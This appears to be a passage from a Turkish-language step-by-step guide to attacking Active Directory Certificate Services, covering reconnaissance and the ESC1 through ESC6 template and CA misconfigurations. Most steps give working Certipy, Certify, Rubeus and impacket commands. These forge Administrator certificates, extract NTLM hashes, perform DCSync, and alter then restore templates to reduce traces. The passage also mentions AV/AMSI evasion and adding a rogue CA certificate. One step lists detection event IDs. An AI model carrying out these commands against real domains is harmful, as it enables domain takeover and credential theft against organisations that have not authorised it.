Herhangi bir AD CS aracına dokunmadan önce, CA sunucularını bulmak için pasif ve yarı-pasif ağ keşfi yapın. CA sunucuları şu portları açar: DCOM/RPC kaydı için RPC endpoint mapper (TCP 135); LDAP/DC iletişimi için SMB (TCP 445); web kayıt arayüzleri için HTTP/HTTPS (TCP 80/443). LDAP sorguları CA adlarını ortaya çıkarır. DNS ise ana bilgisayar adlarını gösterir. Pasif trafik yakalama (Wireshark), sertifika değişim trafiğini açığa çıkarabilir. Ortamda hangi tespit mekanizmalarının bulunduğunu anlamadan gürültülü araçlar çalıştırmaktan kaçının.

**Temel Kavramlar:**
- RPC endpoint mapper: TCP 135 (DCOM enrollment)
- SMB: TCP 445
- LDAP: TCP 389, LDAPS 636
- Web Enrollment: HTTP 80, HTTPS 443
- `nmap` servis tespiti ve betik (script) taraması
- Wireshark sertifika trafiği analizi
- NetBIOS/LLMNR pasif dinleme
- DC'ler için DNS SRV kaydı keşfi
- `_ldap._tcp.pdc._msdcs.domain.local` DNS kayıtları
- Güvenlik duvarı atlatma: yavaş tarama hızları

**Temel Komutlar:**
```bash
# Potansiyel CA sunucularında port taraması yap
nmap -sV -p 80,135,389,443,445,636,9389 10.10.10.0/24
# Sertifika bilgisi için NSE betiği
nmap --script ssl-cert -p 443 10.10.10.10
# Pasif LDAP CA keşfi
ldapsearch -H ldap://10.10.10.10 -x -b "CN=Enrollment Services,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local"
# Sertifika trafiği için Wireshark filtresi
# Filtre: tls.handshake.certificate
```

---

### Adım 17 — Düşük Seviyeli LDAP Sorguları Gerçekleştirme

**Açıklama:**
Certipy veya Certify çalıştırmadan önce, AD CS altyapısı üzerinde ham LDAP keşfi pratiği yapın. Bu, bu araçların arka planda ne yaptığını derinlemesine anlamanızı sağlar ve AV/EDR'nin ofansif araçları engellediği ortamlar için hayati önem taşır. Temel hedefler: `CN=Enrollment Services` (CA'ları bulur), `CN=Certificate Templates` (tüm şablonları ve özniteliklerini bulur), `CN=NTAuthCertificates` (güvenilir CA sertifikalarını bulur), `CN=Public Key Services` kapsayıcısı (tüm AD CS nesnelerinin üst kapsayıcısı).

**Temel Kavramlar:**
- PKI için LDAP arama tabanı (search base): `CN=Public Key Services,CN=Services,CN=Configuration`
- `dNSHostName` özniteliği — `pKIEnrollmentService` içinden CA sunucu adı
- `certificateTemplates` özniteliği — bir CA'da yayınlanan şablonlar
- `msPKI-Certificate-Name-Flag` özniteliği — ESC1 göstergesi
- `msPKI-Enrollment-Flag` özniteliği — onay bayrakları
- `pKIExtendedKeyUsage` özniteliği — EKU OID'leri
- `nTSecurityDescriptor` özniteliği — ACL (alınması için özel LDAP kontrolü gerekir)
- ADSI Edit (Windows GUI): `CN=Configuration` → PKI kapsayıcısına inin
- `ldp.exe` (Windows): GUI LDAP tarayıcısı

**Temel Komutlar:**
```bash
# Tüm şablonları listele
ldapsearch -H ldap://DC -b "CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local" "(objectClass=pKICertificateTemplate)" name msPKI-Certificate-Name-Flag msPKI-Enrollment-Flag pKIExtendedKeyUsage
# CA'ları bul
ldapsearch -H ldap://DC -b "CN=Enrollment Services,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local" "(objectClass=pKIEnrollmentService)"
# Windows yerleşik (native) yöntem
([adsisearcher]"(objectClass=pKIEnrollmentService)").FindAll()
```

---

### Adım 18 — Certipy Denetiminde Uzmanlaşma

**Açıklama:**
Certipy, AD CS keşfi ve istismarı için altın standart araçtır. `find` komutu LDAP'ı sorgular ve tüm yanlış yapılandırılmış şablonları, CA izinlerini ve saldırı yollarını tanımlayan yapılandırılmış bir çıktı üretir. Certipy'nin metin çıktısındaki her alanı inceleyin: `Enabled` (şablon yayınlanmış mı?), `Client Authentication` (PKINIT uyumlu mu?), `Enrollee Supplies Subject` (ESC1 mi?), `Low Privilege` (domain kullanıcıları kayıt olabiliyor mu?), `Requires Manager Approval` (ESC1 engellenmiş mi?), `No Security Extension` (ESC9 ile ilgili mi?), `CA Name`, `Enrollment Endpoint`.

**Temel Kavramlar:**
- `certipy find -vulnerable` — yalnızca istismar edilebilir şablonları filtreler
- `certipy find -text` — insan tarafından okunabilir çıktı
- `certipy find -json` — otomasyon için makine tarafından ayrıştırılabilir çıktı
- `certipy find -bloodhound` — BloodHound'a aktarılabilir JSON
- Şablon alanları: `Enabled`, `Client Authentication`, `Enrollee Supplies Subject`, `Requires Manager Approval`, `Authorized Signatures Required`
- CA alanları: `User Specified SAN`, `Request Disposition`, `Enforce Encryption for Requests`
- Certipy çıktısındaki ESC tanımlama etiketleri
- Çoklu CA ortamlarında birden fazla CA keşfi
- Kimlik bilgisi formatları: kullanıcı adı/parola, NTLM hash, Kerberos bileti

**Temel Komutlar:**
```bash
certipy find -u 'user@domain.local' -p 'password' -dc-ip 10.10.10.10
certipy find -u 'user@domain.local' -p 'password' -dc-ip 10.10.10.10 -vulnerable -text
certipy find -u 'user@domain.local' -p 'password' -dc-ip 10.10.10.10 -bloodhound
# NTLM hash ile
certipy find -u 'user@domain.local' -hashes ':NTLMhash' -dc-ip 10.10.10.10 -vulnerable
```

---

### Adım 19 — Certify ile Dahili Denetimler Gerçekleştirme

**Açıklama:**
Certify, Certipy'nin Windows yerlisi C# eşdeğeridir ve bir Windows ana bilgisayarındaki domain'e dahil edilmiş bir oturumdan çalıştırılmak üzere tasarlanmıştır. AD CS'yi standart bir domain kullanıcısı perspektifinden keşfeder. Gerçekçi bir iç tehdit veya oltalama (phishing) sonrası senaryoyu simüle etmek için yönetici hakları olmadan çalıştırma pratiği yapın. Certify'ın çıktısı doğrudan okunabilir formattadır ve şablon yanlış yapılandırmalarını ESC kategorileriyle eşleştirir. Sonuçları doğrulamak için çıktısını Certipy bulgularıyla çapraz kontrol edin.

**Temel Kavramlar:**
- Certify herhangi bir domain kullanıcısı olarak çalışır (keşif için yetki yükseltme gerekmez)
- `Certify.exe find /vulnerable` — istismar edilebilir şablonları tarar
- `Certify.exe find /enrolleeSuppliesSubject` — ESC1 adaylarını bulur
- `Certify.exe cas` — CA'ları listeler
- `Certify.exe pkiobjects` — PKI LDAP nesnelerini listeler
- Çıktı alanları Certipy'yi yansıtır ancak Windows metin formatındadır
- C# araçlarını çalıştırmak için AMSI ve AV atlatma (evasion)
- Cobalt Strike / execute-assembly üzerinden bellek içi (in-memory) çalıştırma
- Doğrulama için Certipy ve Certify çıktılarının karşılaştırılması

**Temel Komutlar:**
```powershell
# Certify'ı indir ve çalıştır
.\Certify.exe find /vulnerable
.\Certify.exe find /enrolleeSuppliesSubject
.\Certify.exe cas
# Sertifika talep et
.\Certify.exe request /ca:"CA-Server\CA-Name" /template:"TemplateName" /altname:"administrator"
```

---

### Adım 20 — BloodHound ile Saldırı Yollarını Haritalandırma

**Açıklama:**
BloodHound v4+, AD CS düğümlerini (nodes) ve kenarlarını (edges) içerir; bu da düşük yetkili kullanıcılardan sertifika istismarı yoluyla Domain Admin'e giden görsel saldırı yolu analizini mümkün kılar. AD CS'ye özgü kenarlar şunlardır: `Enroll` (şablondan sertifika talep edebilir), `WritePKIEnrollmentFlag`, `WritePKINameFlag`, `ManageCA`, `ManageCertificates`. BloodHound arayüzünü kullanarak hazır AD CS sorgularını çalıştırın: "Find ESC1 Paths", "Find Principals that can DCSync via ADCS", "Find CA Administrators". `-c All` parametresiyle çalıştırılan SharpHound, standart AD verilerinin yanında AD CS verilerini de toplar.

**Temel Kavramlar:**
- BloodHound AD CS düğümleri: `ADCS`, `CertTemplate`, `EnrollmentService`
- BloodHound AD CS kenarları: `Enroll`, `ManageCA`, `ManageCertificates`, `WritePKIEnrollmentFlag`, `WritePKINameFlag`, `NTAuthStore`
- SharpHound `-c All` toplama seçeneği AD CS'yi içerir
- AD CS saldırı yolları için hazır BloodHound sorguları
- Özel AD CS analizi için Cypher sorguları
- BloodHound Community Edition ve BloodHound Enterprise farkı
- Yol analizi: düşük yetkili kullanıcı → ESC1 şablonu → Domain Admin
- Kayıt (enrollment) haklarına giden grup üyeliği zincirleri
- Ele geçirilen (owned) düğümlerin işaretlenmesi ve saldırı yolu önceliklendirmesi

**Temel Komutlar:**
```bash
# SharpHound'u çalıştır (tüm verileri topla)
SharpHound.exe -c All --zipfilename bloodhound_data.zip
# ZIP dosyasını BloodHound arayüzüne yükle
# Yararlı Cypher sorgusu: Domain Users grubunun kayıt olabildiği şablonları bul
MATCH (n:CertTemplate) WHERE n.enrolleesuppliessubject = true RETURN n.name, n.ekus
# Ele geçirilen (owned) kullanıcıdan sertifika yoluyla DA'ya giden yolu bul
MATCH p = shortestPath((u:User {owned:true})-[*1..]->(g:Group {name:"DOMAIN ADMINS@DOMAIN.LOCAL"})) RETURN p
```

---

## Aşama 3 — Yanlış Yapılandırılmış Şablon İstismarı ESC1–ESC4 (Adım 21–30)

> **Hedef:** SpecterOps tarafından tanımlanan ve herhangi bir domain kullanıcısının anında yetki yükseltmesine olanak tanıyan klasik şablon düzeyindeki yanlış yapılandırmaları incelemek.

---

### Adım 21 — ESC1 Analizi (Enrollee Supplies Subject)

**Açıklama:**
ESC1, en sık karşılaşılan ve en doğrudan istismar edilebilen AD CS zafiyetidir. Bir şablonda dört koşulun aynı anda doğru olmasını gerektirir: (1) şablon bir kimlik doğrulama EKU'suna (Client Auth, Smartcard Logon veya Any Purpose) sahiptir; (2) `msPKI-Certificate-Name-Flag` içinde `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` bayrağı ayarlıdır ve bu da talep edenin isteğe bağlı Subject ve SAN belirtmesine izin verir; (3) yönetici onayı GEREKMİYORDUR (`CT_FLAG_PEND_ALL_REQUESTS` ayarlı değildir); (4) düşük yetkili bir grup (Domain Users, Authenticated Users) kayıt (enrollment) haklarına sahiptir. Dördü birden doğru olduğunda, herhangi bir domain kullanıcısı kendisini Domain Administrator olarak gösteren bir sertifika talep edebilir.

**Temel Kavramlar:**
- `msPKI-Certificate-Name-Flag` içinde `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` = 0x00000001
- Kimlik doğrulama EKU gereksinimi: Client Auth VEYA Smartcard Logon VEYA Any Purpose
- `msPKI-Enrollment-Flag` içinde `CT_FLAG_PEND_ALL_REQUESTS` = 0x00000002 (ayarlıysa ESC1'i engeller)
- `msPKI-RA-Signature` = 0 (yetkili imza gerekmez — aksi halde ESC3 zincirlemesi gerekir)
- UPN enjeksiyonu: SAN içinde `administrator@domain.local`
- Kayıt (enrollment) hakkının verildiği gruplar: Domain Users, Authenticated Users, Everyone
- Certipy tespiti: `[!] Vulnerabilities: ESC1`
- `msPKI-Cert-Template-OID` — talepler için şablon OID'si
- CA'nın kendisi, SAN'daki UPN'nin talep eden kullanıcıyla eşleşip eşleşmediğini DOĞRULAMAZ

---

### Adım 22 — ESC1 İstismarını Uygulama

**Açıklama:**
ESC1 zafiyetine sahip olduğu tespit edilen bir şablon ile SAN alanında Domain Administrator'ın UPN'sini belirterek bir sertifika talep edin. Bu işlem, KDC'nin bakış açısından geçerli bir Administrator sertifikasını temsil eden bir `.pfx` dosyası üretir. CA, talep eden kişinin belirtilen kullanıcı OLUP OLMADIĞINI doğrulamadan sertifikayı imzalar. Saldırı tek bir Certipy komutuyla tamamlanır: `-upn administrator@domain.local` parametresiyle `certipy req`.

**Temel Kavramlar:**
- Sertifika talebi için Certipy `req` komutu
- `-upn` bayrağı: SAN içine enjekte edilecek UPN'yi belirtir
- `-ca` bayrağı: hedef CA adını belirtir
- `-template` bayrağı: zafiyetli şablon adını belirtir
- Çıktı: `administrator.pfx` — domain CA tarafından imzalanmış, Administrator olduğunu iddia eden sertifika
- PFX parolası: Certipy rastgele bir parola belirler ve çıktıda gösterir
- CA'nın doğruladıkları: zincir tamam + şablon koşulları sağlandı + kayıt hakları var = sertifika düzenlenir
- CA'nın DOĞRULAMADIKLARI: talep eden kişi belirttiği UPN'nin sahibi mi?
- ESC1'i mümkün kılan temel mantık hatası budur

**Temel Komutlar:**
```bash
# ESC1 sertifikası talep et (Certipy)
certipy req -u 'lowpriv@domain.local' -p 'password' -ca 'CORP-CA' -template 'ESC1-Template' -upn 'administrator@domain.local' -dc-ip 10.10.10.10
# Çıktı: administrator.pfx

# ESC1 sertifikası talep et (Windows üzerinde Certify + Rubeus)
Certify.exe request /ca:"CA-Server\CORP-CA" /template:"ESC1-Template" /altname:"administrator"
# Çıktı: cert.pem → PFX'e dönüştür → Rubeus ile kullan
```

---

### Adım 23 — PKINIT ile TGT ve NTLM Hash Elde Etme

**Açıklama:**
Administrator sertifikası (`.pfx`) ile, Administrator olarak bir Kerberos TGT almak için PKINIT üzerinden KDC'ye kimlik doğrulaması yapın. Certipy'nin `auth` komutu bunu otomatikleştirir ve ayrıca TGT'nin PAC yapısından Administrator'ın NTLM hash'ini çıkarmak için U2U tekniğini kullanır. NTLM hash'i ile düz metin parolaya ihtiyaç duymadan domain'deki herhangi bir servise Pass-the-Hash uygulayabilir ve tam bir DCSync işlemine geçebilirsiniz.

**Temel Kavramlar:**
- İstemci sertifikası kullanarak PKINIT kimlik doğrulaması
- Certipy `auth` komutu: PKINIT + NTLM çıkarımını gerçekleştirir
- Rubeus `asktgt /certificate`: PKINIT gerçekleştirir, `.kirbi` TGT üretir
- TGT PAC'tan NTLM hash çıkarımı (User-to-User tekniği)
- Çıkarılan NTLM hash'i ile Pass-the-Hash (PtH)
- Kerberos TGT ile Pass-the-Ticket (PtT)
- NTLM hash ile DCSync: `secretsdump.py` veya Mimikatz `lsadump::dcsync`
- DCSync üzerinden `krbtgt` hash çıkarımı → Golden Ticket
- Saat farkı (clock skew) gereksinimi: saldırganın saati KDC'nin 5 dakika içinde olmalıdır

**Temel Komutlar:**
```bash
# Kimlik doğrulaması yap ve NTLM hash çıkar (Certipy)
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10 -username administrator -domain domain.local
# Çıktı: administrator NTLM hash'i

# DCSync gerçekleştirmek için Pass-the-Hash
impacket-secretsdump -hashes ':NTLMhash' 'domain.local/administrator@10.10.10.10'

# Rubeus PKINIT + PTT
Rubeus.exe asktgt /certificate:base64pfx /password:pfxpass /domain:domain.local /dc:10.10.10.10 /ptt
# Ardından mevcut kullanıcının enjekte edilmiş TGT'si ile Kerberos destekli herhangi bir aracı kullanın
```

---

### Adım 24 — ESC2 Çözümlemesi (Any Purpose / EKU Yok)

**Açıklama:**
ESC2, bir şablon "Any Purpose" EKU'sunu (`2.5.29.37.0`) belirttiğinde veya tamamen boş bir EKU listesine sahip olduğunda ortaya çıkar. Her iki koşul da düzenlenen sertifikanın HERHANGİ BİR amaç için kullanılabileceği anlamına gelir — istemci kimlik doğrulaması (PKINIT), kod imzalama (code signing), sunucu kimlik doğrulaması vb. dahil. Kayıt koşulları (düşük yetkili kullanıcılara kayıt hakları, yönetici onayı olmaması) ESC1 ile aynıdır. ESC1'den farklı olarak, kayıt olan kişinin SAN belirtmesi GEREKMEZ — ancak belirtebiliyorsa doğrudan bir ESC1'e dönüşür. Belirtemiyorsa, sertifika bir Enrollment Agent sertifikası olarak kullanılabilir (ESC3 ile aynı).

**Temel Kavramlar:**
- Any Purpose EKU OID: `2.5.29.37.0`
- Boş EKU listesi = kısıtlama yok = Any Purpose ile eşdeğer
- ESC1'den farkı: ESC2, `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` gerektirmez
- ESC2 sertifikası enrollment agent olarak kullanılabilir (ESC3 tarzı saldırıya yol açar)
- Kayıt olanın özne belirleyebildiği ESC2 sertifikası → fiilen ESC1
- Certipy tespiti: `[!] Vulnerabilities: ESC2`
- PKINIT'te EKU kontrolü: KDC, Any Purpose değerini kimlik doğrulaması için geçerli kabul eder

---

### Adım 25 — ESC3 Çözümlemesi (Certificate Request Agent)

**Açıklama:**
ESC3, Enrollment Agent EKU'sunu (`1.3.6.1.4.1.311.20.2.1`) istismar eder. Bu EKU'ya sahip bir sertifika, sahibinin diğer AD ilkeleri (principals) ADINA sertifika talepleri göndermesine olanak tanır — yani kayıt (enrollment) sürecinde domain'deki herhangi bir kullanıcıyı taklit edebilir. Bu, akıllı kart dağıtımı için meşru bir özelliktir, ancak yetkisiz bir kullanıcı Enrollment Agent sertifikası alabildiğinde bir saldırı primitifine dönüşür. Saldırı iki aşamalı bir süreçtir (bkz. Adım 26).

**Temel Kavramlar:**
- Enrollment Agent EKU OID: `1.3.6.1.4.1.311.20.2.1`
- `CT_FLAG_IS_CA` ile enrollment agent arasındaki fark
- `msPKI-RA-Signature` = 0: ek imza gerekmez
- Şablon 1: düşük yetkili kullanıcıya Enrollment Agent sertifikası verir (ESC3 şablon 1)
- Şablon 2: Enrollment Agent imzası gerektiren ancak diğer kullanıcılar için kayda izin veren ikinci bir şablon (ESC3 şablon 2)
- CA düzeyinde Enrollment Agent kısıtlamaları: `certsrv.msc` → CA özellikleri → Enrollment Agents
- Kısıtlı (restricted) ve kısıtsız (unrestricted) enrollment agent yapılandırması
- Certipy tespiti: `[!] Vulnerabilities: ESC3`

---

### Adım 26 — İki Aşamalı ESC3 Saldırısını Uygulama

**Açıklama:**
Aşama 1: Certificate Request Agent EKU'suna sahip bir şablondan Enrollment Agent sertifikası talep edin. Aşama 2: Bu Enrollment Agent sertifikasını kullanarak `administrator@domain.local` adına ikinci bir şablon için sertifika talebini ortak imzalayın (co-sign). İkinci şablon bir kimlik doğrulama EKU'suna sahip olmalı ve enrollment agent imzalarına izin vermelidir. CA, Administrator kimliğini taşıyan bir sertifika düzenler ve bu sertifika tıpkı ESC1'deki gibi PKINIT için kullanılabilir.

**Temel Kavramlar:**
- Aşama 1: ESC3 şablonuna karşı `certipy req` → Enrollment Agent `.pfx` elde eder
- Aşama 2: `certipy req -on-behalf-of 'domain\administrator' -pfx agent.pfx` → Yönetici sertifikası elde eder
- Certipy'deki `-on-behalf-of` bayrağı taklit edilen ilkeyi (principal) belirtir
- İkinci şablon enrollment agent imzalarını kabul etmelidir (`msPKI-RA-Signature` > 0)
- İkinci şablon kimlik doğrulama EKU'suna sahip olmalıdır
- CA, adına talep edilen (on-behalf-of) sertifikayı vermeden önce Enrollment Agent sertifika zincirini ve imzasını doğrular
- Son adım: Yönetici sertifikasını `certipy auth` ile kullanın — ESC1 bitiş aşamasıyla aynıdır

**Temel Komutlar:**
```bash
# Aşama 1: Enrollment Agent sertifikası al
certipy req -u 'user@domain.local' -p 'password' -ca 'CORP-CA' -template 'ESC3-Template1' -dc-ip 10.10.10.10
# Çıktı: user.pfx (Enrollment Agent sertifikası)

# Aşama 2: adına (on-behalf-of) Yönetici sertifikası talep et
certipy req -u 'user@domain.local' -p 'password' -ca 'CORP-CA' -template 'User' -on-behalf-of 'domain\administrator' -pfx user.pfx -dc-ip 10.10.10.10
# Çıktı: administrator.pfx

# Kimlik doğrulaması yap
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10
```

---

### Adım 27 — ESC4 Analizi (Şablon Erişim Kontrolü İstismarı)

**Açıklama:**
ESC4, düşük yetkili bir ilkenin (principal) bir sertifika şablonunun AD nesnesi üzerinde yazma izinlerine sahip olması durumunda ortaya çıkar — özellikle `WriteDacl`, `WriteOwner`, `WriteProperty` (tam) veya `GenericWrite` hakları veren ACE'ler. Bu izinler, saldırganın güvenli bir şablonu ESC1 zafiyetli bir şablona dönüştürmek için şablon özniteliklerini (EKU'lar, ad bayrakları, kayıt hakları) değiştirmesine, ardından istismar etmesine ve isteğe bağlı olarak orijinal yapılandırmayı geri yüklemesine olanak tanır. Temel nokta şudur: şablon nesneleri ACL'lere sahip sıradan LDAP nesneleridir ve AD ACL yanlış yapılandırmaları doğal olarak PKI saldırı yüzeyine uzanır.

**Temel Kavramlar:**
- ESC4 ile ilgili AD ACE türleri: `WriteDacl`, `WriteOwner`, `GenericWrite`, `WriteProperty`
- `GenericAll` — şablon nesnesi üzerinde tam kontrol
- Belirli öznitelikler ve tüm öznitelikler üzerinde `WriteProperty` farkı
- `WriteDacl` — kendinize tam kontrol verebilirsiniz
- `WriteOwner` — sahipliği alabilir, ardından kendinize tam kontrol verebilirsiniz
- Certipy tespiti: `[!] Vulnerabilities: ESC4`
- Hedef: `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` eklemek için `msPKI-Certificate-Name-Flag` değerini değiştirme
- Hedef: Client Authentication OID eklemek için `pKIExtendedKeyUsage` değerini değiştirme
- Hedef: saldırgana kayıt hakları eklemek için `nTSecurityDescriptor` değerini değiştirme
- ACL istismar eden gruplar: şablon nesnesi üzerinde GenericWrite yetkisine sahip Domain Users

---

### Adım 28 — Şablon Değişikliği ve Geri Alma (Rollback) İşlemi

**Açıklama:**
ESC4 istismarı üç aşamadan oluşur: (1) ESC1 koşullarını etkinleştirmek için Certipy'nin `template` komutunu kullanarak şablonu değiştirin; (2) UPN enjeksiyonu ile `certipy req` kullanarak istismar edin; (3) Tespit izini en aza indirmek için orijinal şablon yapılandırmasını geri yükleyin. Certipy'nin `template -save-old` bayrağı değişiklikten önce orijinal öznitelikleri kaydeder, `-configuration original.json` ise istismardan sonra bunları geri yükler. Bu temizlik adımı, gizlilik gerektiren operasyonlar için operasyonel olarak önemlidir.

**Temel Kavramlar:**
- Certipy `template` alt komutu
- `-save-old` bayrağı: değişiklikten önce mevcut şablon özniteliklerini JSON olarak kaydeder
- `-configuration` bayrağı: şablonu geri yüklemek için kaydedilmiş bir JSON yapılandırmasını uygular
- Değiştirilenler: `msPKI-Certificate-Name-Flag`, `pKIExtendedKeyUsage`, ACL
- Zaman çizelgesi: şablon değiştirilmeli, sertifika talep edilmeli, şablon geri yüklenmeli — sırayla
- Değişiklik için gereken LDAP yazma izinleri (ESC4 ACL yanlış yapılandırması)
- Olay günlüğü (Event Log) izleri: şablon nesnelerindeki LDAP yazma işlemleri (DC üzerinde Event 5136)
- Operasyonel tempo: değiştir → AD çoğaltmasını (replication) bekle → sertifika talep et → geri yükle

**Temel Komutlar:**
```bash
# Şablonu ESC1 olacak şekilde değiştir (ve orijinalini kaydet)
certipy template -u 'user@domain.local' -p 'password' -template 'ESC4-Template' -save-old -dc-ip 10.10.10.10
# Şimdi ESC1 olarak istismar et
certipy req -u 'user@domain.local' -p 'password' -ca 'CORP-CA' -template 'ESC4-Template' -upn 'administrator@domain.local' -dc-ip 10.10.10.10
# Kimlik doğrulaması yap
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10
# Orijinal şablonu geri yükle
certipy template -u 'user@domain.local' -p 'password' -template 'ESC4-Template' -configuration ESC4-Template.json -dc-ip 10.10.10.10
```

---

### Adım 29 — Etki Alanları Arası (Cross-Domain) Şablonları Hedefleme

**Açıklama:**
Çoklu etki alanına (multi-domain) sahip bir AD ormanında, sertifika şablonları Configuration NC içinde tüm orman genelinde çoğaltılır. Kök etki alanı CA'sı tarafından yayınlanan bir şablon, tüm alt etki alanlarındaki kullanıcıları içeren `Authenticated Users` grubuna kayıt (enrollment) hakları vermiş olabilir. Bu nedenle, bir alt etki alanındaki ele geçirilmiş bir kullanıcı, kök etki alanı şablonuna kayıt olabilir, SAN içine kök etki alanı `Administrator@corp.local` UPN'sini enjekte edebilir ve kök etki alanı Administrator'ı olarak kimlik doğrulaması yapmak için bir sertifika elde edebilir. Bu, etki alanı güven sınırlarını aşan etki alanları arası bir yetki yükseltme yoludur.

**Temel Kavramlar:**
- Configuration NC çoğaltması: tüm orman genelinde, tüm şablon nesnelerini içerir
- `Authenticated Users` kayıt hakkı tüm orman kullanıcılarını kapsar
- Etki alanları arası PKINIT: alt etki alanı kullanıcısı kök etki alanı KDC'sine kimlik doğrulaması yapar
- `NTAuthCertificates` de orman genelindedir — kök etki alanı CA'sına her yerde güvenilir
- Etki alanları arası kimlik doğrulaması için Certipy `-dc-ip` parametresi kök etki alanı DC'sini hedeflemelidir
- Çoklu orman (multi-forest) ve tekli orman (single-forest) güven etkileri
- Orman güvenlerindeki Selective Authentication, ormanlar arası kaydı kısıtlayabilir
- Hedefleme: alt etki alanı kullanıcısından SAN içinde `administrator@rootdomain.local` UPN kullanımı

**Temel Komutlar:**
```bash
# Alt etki alanı kullanıcısından kök etki alanı CA'sını hedefle
certipy req -u 'childuser@child.corp.local' -p 'password' -ca 'CORP-CA' -template 'VulnerableTemplate' -upn 'administrator@corp.local' -dc-ip 10.10.10.1
# Kök DC'ye karşı kimlik doğrulaması yap
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.1 -username administrator -domain corp.local
```

---

### Adım 30 — ESC1–ESC4 İçin Olay Günlüklerini (Event Logs) İnceleme

**Açıklama:**
ESC1–ESC4 istismarının savunma izlerini anlamak hem kırmızı takım (red team) raporlaması hem de mavi takım (blue team) tespit mühendisliği için kritik öneme sahiptir. Temel Windows Güvenlik Olay Kimlikleri (Event IDs): **4886** — "Certificate Services received a certificate request" (sertifika talebi alındı); **4887** — "Certificate Services approved a certificate request and issued a certificate" (talep onaylandı ve sertifika verildi — talep eden adı, şablon ve verilen sertifika seri numarasını içerir); **4888** — "Certificate Services denied a certificate request" (talep reddedildi). DC'ler üzerinde: **4768** — Kerberos TGT talebi (PKINIT talepleri `Certificate` ön kimlik doğrulama türüne sahiptir). **5136** — dizin hizmeti nesne değişikliği (ESC4'teki şablon değişikliği).

**Temel Kavramlar:**
- Event ID 4886: sertifika talebi alındı (CA sunucusunda)
- Event ID 4887: sertifika düzenlendi — `Requester`, `Template`, `Serial Number`, `Subject` alanlarını içerir
- Event ID 4888: sertifika reddedildi
- Event ID 4768: Kerberos TGT talebi — `Pre-Auth Type: 16` PKINIT'i gösterir
- Event ID 5136: AD nesne özniteliği değişikliği (ESC4 şablon değişiklikleri, DC üzerinde loglanır)
- Windows Event Log sağlayıcısı: `Microsoft-Windows-Security-Auditing`
- CA tarafı denetim politikası: `certsrv.msc` → CA özellikleri → Auditing sekmesi
- Şüpheli göstergeler: düşük yetkili bir kullanıcının SAN içinde Domain Admin UPN'si ile sertifika talep etmesi
- SIEM korelasyonu: 4887 (yönetici olmayan kullanıcıya yönetici sertifikası verilmesi) → 4768 PKINIT → 4624 oturum açma
- AD CS istismar tespiti için Sigma kuralları

---

## Aşama 4 — Mimari, Erişim Kontrolü ve Relay Saldırıları ESC5–ESC8 (Adım 31–40)

> **Hedef:** Saldırı yüzeyinizi CA düzeyindeki izinlere, PKI kapsayıcı ACL'lerine ve AD CS web arayüzlerine yönelik ağ tabanlı NTLM relay saldırılarına genişletmek.

---

### Adım 31 — ESC5 Analizi (PKI Nesnesi ACL İstismarı)

**Açıklama:**
ESC5, yalnızca şablonları değil, PKI altyapısının kendisini oluşturan AD nesnelerindeki ACL yanlış yapılandırmalarını kapsayan geniş bir kategoridir. Denetlenecek kritik nesneler: AD'deki CA bilgisayar nesnesi (yazma erişimi makinenin deposuna sahte sertifikalar eklemeye izin verir), `CN=Public Key Services` kapsayıcısı (yazma erişimi nesne eklemeye olanak tanır), `CN=Certificate Templates` kapsayıcısı (yazma erişimi yeni şablon nesneleri oluşturmaya izin verir), `CN=Certification Authorities` kapsayıcısı ve `CN=NTAuthCertificates` nesnesi (buradaki yazma erişimi sahte bir CA sertifikası eklemeye izin vererek sahte sertifikaların PKINIT için güvenilir olmasını sağlar). ESC5, mimari açıdan en büyük etkiye sahip varyanttır.

**Temel Kavramlar:**
- `CN=Public Key Services,CN=Services,CN=Configuration` ACL'si
- `CN=NTAuthCertificates` yazma erişimi — sahte CA sertifikaları eklemeye izin verir (PKINIT atlatmasına yol açar)
- `CN=Certificate Templates` kapsayıcısı yazma yetkisi — yeni şablon nesneleri oluşturmaya izin verir
- `CN=Certification Authorities` yazma yetkisi — kök CA nesneleri eklemeye/değiştirmeye izin verir
- CA bilgisayar nesnesi `WriteDacl`/`GenericWrite` — CA üzerinde yerel yönetici olma yolunu açar
- `certutil -dspublish` — sertifikaları NTAuthCertificates'a yayınlar
- `HKLM\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration` — kayıt defteri tabanlı CA yapılandırması
- Certipy: `certipy find` bu kapsayıcılardaki ACL'leri raporlar
- BloodHound ESC5 tespiti: PKI kapsayıcı nesneleri üzerindeki kenarlar

**Temel Komutlar:**
```powershell
# NTAuthCertificates ACL'sini kontrol et
(Get-Acl "AD:CN=NTAuthCertificates,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local").Access
# NTAuthCertificates'a sahte sertifika ekle (yazma yetkiniz varsa)
certutil -dspublish -f rogue-ca.crt NTAuthCA
```

---

### Adım 32 — ESC6 Çözümlemesi (CA Yapılandırma Bayrağı İstismarı)

**Açıklama:**
ESC6, CA düzeyindeki `EDITF_ATTRIBUTESUBJECTALTNAME2` bayrağını istismar eder. Bu bayrak CA sunucusunda etkinleştirildiğinde (herhangi bir şablonda değil), şablon ne belirtirse belirtsin CA HERHANGİ BİR sertifika talebindeki `SAN` özniteliğini dikkate alır. Bu, `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` ayarlı OLMAYAN şablonların bile isteğe bağlı UPN enjekte etmek için istismar edilebileceği anlamına gelir. CA bu bayrağa sahip olduğunda, düşük yetkili kayda izin veren ve kimlik doğrulama EKU'suna sahip herhangi bir şablon ESC1 eşdeğeri bir saldırı yoluna dönüşür. Bu bayrak bazen yöneticiler tarafından eski sistemlerle uyumluluk nedenleriyle etkinleştirilir.

**Temel Kavramlar:**
- `EDITF_ATTRIBUTESUBJECTALTNAME2` — CA düzeyinde kayıt defteri bayrağı
- Konum: `HKLM\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\<CA-Name>\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy`
- Bayrak değeri: `EditFlags` DWORD içinde `0x00040000`
